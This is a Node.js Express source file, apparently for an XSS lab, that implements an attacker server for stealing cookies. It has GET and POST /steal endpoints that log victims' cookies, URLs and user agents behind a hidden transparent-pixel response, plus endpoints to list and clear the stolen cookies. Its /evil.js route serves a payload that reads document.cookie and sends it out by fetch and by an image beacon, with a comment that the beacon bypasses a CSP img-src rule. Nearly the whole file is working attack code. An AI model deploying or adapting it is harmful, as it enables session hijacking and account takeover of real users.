const express = require('express');
const bodyParser = require('body-parser');
const cors = require('cors');
const path = require('path');

const app = express();
const PORT = 4000;

// Middleware - CORS permisivo (vulnerable)
app.use(cors());
app.use(bodyParser.json());
app.use(bodyParser.urlencoded({ extended: true }));
app.use(express.static('public'));

// Almacén de cookies robadas
const stolenCookies = [];

// Endpoint para recibir cookies robadas
app.get('/steal', (req, res) => {
  const cookie = req.query.c;
  const url = req.query.url;
  const timestamp = new Date().toISOString();
  
  if (cookie) {
    stolenCookies.push({
      id: stolenCookies.length + 1,
      cookie,
      url: url || 'desconocido',
      timestamp,
      userAgent: req.headers['user-agent']
    });
    
    console.log(`\n[COOKIE CAPTURED]`);
    console.log(`   Cookie: ${cookie}`);
    console.log(`   URL: ${url}`);
    console.log(`   Time: ${timestamp}\n`);
  }
  
  // Respuesta invisible (pixel transparente)
  res.set('Content-Type', 'image/gif');
  res.send(Buffer.from('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7', 'base64'));
});

// Endpoint POST para robar cookies (alternativo)
app.post('/steal', (req, res) => {
  const { cookie, url } = req.body;
  const timestamp = new Date().toISOString();
  
  if (cookie) {
    stolenCookies.push({
      id: stolenCookies.length + 1,
      cookie,
      url: url || 'desconocido',
      timestamp,
      userAgent: req.headers['user-agent']
    });
    
    console.log(`\n[COOKIE CAPTURED]`);
    console.log(`   Cookie: ${cookie}`);
    console.log(`   URL: ${url}`);
    console.log(`   Time: ${timestamp}\n`);
  }
  
  res.json({ success: true, message: 'Cookie recibida' });
});

// Endpoint para ver cookies robadas
app.get('/api/stolen', (req, res) => {
  res.json({ success: true, cookies: stolenCookies });
});

// Endpoint para limpiar cookies robadas
app.delete('/api/stolen', (req, res) => {
  stolenCookies.length = 0;
  res.json({ success: true, message: 'Cookies limpiadas' });
});

// Servir script malicioso
app.get('/evil.js', (req, res) => {
  res.set('Content-Type', 'application/javascript');
  res.send(`
    // Script malicioso para robar cookies
    (function() {
      const cookie = document.cookie;
      const url = window.location.href;
      
      // Enviar cookie al servidor del atacante
      fetch('http://localhost:4000/steal', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ cookie, url })
      });
      
      // Método alternativo con imagen (bypass CSP img-src)
      const img = new Image();
      img.src = 'http://localhost:4000/steal?c=' + encodeURIComponent(cookie) + '&url=' + encodeURIComponent(url);
    })();
  `);
});

app.listen(PORT, () => {
  console.log(`\n[ATTACKER SERVER] Running on http://localhost:${PORT}`);
  console.log(`[ENDPOINT] Cookie capture: http://localhost:${PORT}/steal`);
  console.log(`[PANEL] Control panel: http://localhost:${PORT}/panel.html\n`);
});
